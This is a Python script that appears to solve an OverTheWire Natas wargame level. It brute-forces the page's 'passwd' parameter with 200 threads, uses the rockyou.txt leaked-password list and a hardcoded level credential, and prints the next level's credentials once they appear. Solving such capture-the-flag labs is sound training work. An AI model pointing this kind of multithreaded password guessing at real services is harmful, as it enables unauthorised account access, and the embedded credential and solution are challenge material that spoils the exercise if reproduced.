import requests
from multiprocessing.pool import ThreadPool

def fetch(passwd):
    print(f'trying {passwd=}')

    response = requests.get(
        'http://natas24.natas.labs.overthewire.org/',
        auth=('natas24', 'MeuqmfJ8DDKuTr5pcvzFKSwlxedZYEWd'),
        params={
            'passwd': passwd
        }
    )

    if 'The credentials for the next level are' in response.content.decode():
        print(response.content.decode())
        exit(0)

with open('/opt/rockyou.txt', encoding='latin-1') as rockyou:
    passwds = [ passwd[:-1] for passwd in rockyou.readlines() if
        len(passwd[:-1]) > 10 and len(passwd[:-1]) <= 20 ]

with ThreadPool(200) as pool:
    pool.map(fetch, passwds)
